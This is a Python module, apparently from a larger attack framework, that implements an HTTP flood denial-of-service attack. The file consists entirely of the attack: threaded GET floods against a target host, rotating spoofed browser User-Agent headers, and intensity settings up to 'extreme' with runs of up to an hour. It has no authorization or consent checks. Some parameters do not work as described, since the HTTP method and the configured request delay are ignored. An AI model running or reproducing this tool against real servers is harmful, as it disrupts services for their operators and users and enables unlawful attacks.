#!/usr/bin/env python3
"""
HTTP Flood Attack Module
Sends multiple HTTP requests to overwhelm the target server
"""

import time
import random
import string
import requests
import threading
from typing import Dict, Any
from .base_attack import BaseAttack

class HTTPFloodAttack(BaseAttack):
    """HTTP Flood Attack Implementation"""
    
    def __init__(self):
        super().__init__()
        self.threads = []
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 14_7_1 like Mac OS X) AppleWebKit/605.1.15',
            'Mozilla/5.0 (Android 11; Mobile; rv:68.0) Gecko/68.0 Firefox/88.0'
        ]
    
    def get_name(self) -> str:
        return "HTTP Flood Attack"
    
    def get_description(self) -> str:
        return "Sends multiple HTTP requests to overwhelm the target server with traffic"
    
    def get_parameters(self) -> Dict[str, Any]:
        return {
            'attack_intensity': {
                'type': 'select',
                'default': 'medium',
                'options': ['low', 'medium', 'high', 'extreme'],
                'description': 'Attack intensity level (affects request count and concurrency)'
            },
            'duration': {
                'type': 'int',
                'default': 60,
                'min': 10,
                'max': 3600,
                'description': 'Attack duration in seconds (0 = until manual stop)'
            },
            'request_count': {
                'type': 'int',
                'default': 1000,
                'min': 100,
                'max': 50000,
                'description': 'Number of requests to send'
            },
            'concurrent_requests': {
                'type': 'int',
                'default': 50,
                'min': 10,
                'max': 500,
                'description': 'Number of concurrent requests'
            },
            'request_delay': {
                'type': 'float',
                'default': 0.01,
                'min': 0.001,
                'max': 5.0,
                'description': 'Delay between requests (seconds)'
            },
            'method': {
                'type': 'select',
                'options': ['GET', 'POST', 'HEAD'],
                'default': 'GET',
                'description': 'HTTP method to use'
            },
            'payload_size': {
                'type': 'int',
                'default': 1024,
                'min': 100,
                'max': 10000,
                'description': 'Size of POST payload in bytes'
            }
        }
    
    def _apply_intensity_settings(self, intensity: str, base_count: int, base_concurrent: int, base_delay: float):
        """Apply intensity multipliers to attack parameters"""
        intensity_settings = {
            'low': {'count_multiplier': 0.5, 'concurrent_multiplier': 0.5, 'delay_multiplier': 2.0},
            'medium': {'count_multiplier': 1.0, 'concurrent_multiplier': 1.0, 'delay_multiplier': 1.0},
            'high': {'count_multiplier': 2.0, 'concurrent_multiplier': 2.0, 'delay_multiplier': 0.5},
            'extreme': {'count_multiplier': 5.0, 'concurrent_multiplier': 3.0, 'delay_multiplier': 0.1}
        }
        
        settings = intensity_settings.get(intensity, intensity_settings['medium'])
        
        adjusted_count = int(base_count * settings['count_multiplier'])
        adjusted_concurrent = int(base_concurrent * settings['concurrent_multiplier'])
        adjusted_delay = base_delay * settings['delay_multiplier']
        
        return adjusted_count, adjusted_concurrent, adjusted_delay
    
    def _execute_attack(self) -> None:
        """Execute HTTP flood attack"""
        try:
            # Apply intensity settings
            intensity = self.params.get('attack_intensity', 'medium')
            request_count, concurrent_requests, request_delay = self._apply_intensity_settings(
                intensity,
                self.params.get('request_count', 1000),
                self.params.get('concurrent_requests', 50),
                self.params.get('request_delay', 0.01)
            )
            
            # Get other parameters
            method = self.params.get('method', 'GET')
            duration = self.params.get('duration', 0)
            
            # Set attack as running
            self.is_running = True
            self.stats['start_time'] = time.time()
            
            print(f"Starting HTTP flood attack on {self.target['host']}")
            print(f"Parameters: {request_count} requests, {concurrent_requests} concurrent, {duration}s duration")
            
            # Start attack threads
            requests_per_thread = max(1, request_count // concurrent_requests)
            for i in range(concurrent_requests):
                thread = threading.Thread(target=self._attack_worker, args=(requests_per_thread, method))
                thread.daemon = True
                thread.start()
                self.threads.append(thread)
            
            # Stop after duration
            if duration > 0:
                threading.Timer(duration, self.stop).start()
            
        except Exception as e:
            self._add_error(f"HTTP flood execution error: {str(e)}")
            self.is_running = False
            self.stats['end_time'] = time.time()
    
    def _attack_worker(self, requests_per_thread: int, method: str):
        """Worker thread for sending requests"""
        for i in range(requests_per_thread):
            if not self.is_running:
                break
                
            try:
                # Prepare URL
                protocol = 'https' if self.target.get('use_ssl', False) else 'http'
                port = self.target.get('port', 80)
                host = self.target['host']
                path = self.target.get('path', '/')
                
                # Remove protocol from host if present
                if host.startswith('http://') or host.startswith('https://'):
                    host = host.split('://', 1)[1]
                
                url = f"{protocol}://{host}:{port}{path}"
                
                # Prepare headers
                headers = {
                    'User-Agent': random.choice(self.user_agents),
                    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                    'Accept-Language': 'en-US,en;q=0.5',
                    'Accept-Encoding': 'gzip, deflate',
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                }
                
                # Send request
                start_time = time.time()
                response = requests.get(url, headers=headers, timeout=10)
                response_time = (time.time() - start_time) * 1000
                
                # Update stats
                self.stats['requests_sent'] += 1
                self.stats['bytes_sent'] += len(response.content)
                self.stats['response_times'].append(response_time)
                
                if response.status_code < 400:
                    self.stats['successful_requests'] += 1
                else:
                    self.stats['failed_requests'] += 1
                
                # Track status codes
                status = str(response.status_code)
                if status in self.stats['status_codes']:
                    self.stats['status_codes'][status] += 1
                else:
                    self.stats['status_codes'][status] = 1
                
                print(f"Request {self.stats['requests_sent']}: {response.status_code} ({response_time:.2f}ms)")
                
            except Exception as e:
                self.stats['failed_requests'] += 1
                self.stats['errors'].append(str(e))
                print(f"Request error: {e}")
            
            # Small delay between requests
            time.sleep(0.1)
    
    def stop(self) -> None:
        """Stop the attack and cleanup"""
        super().stop()
        self.stats['end_time'] = time.time()
        print(f"Attack stopped. Total requests: {self.stats['requests_sent']}")
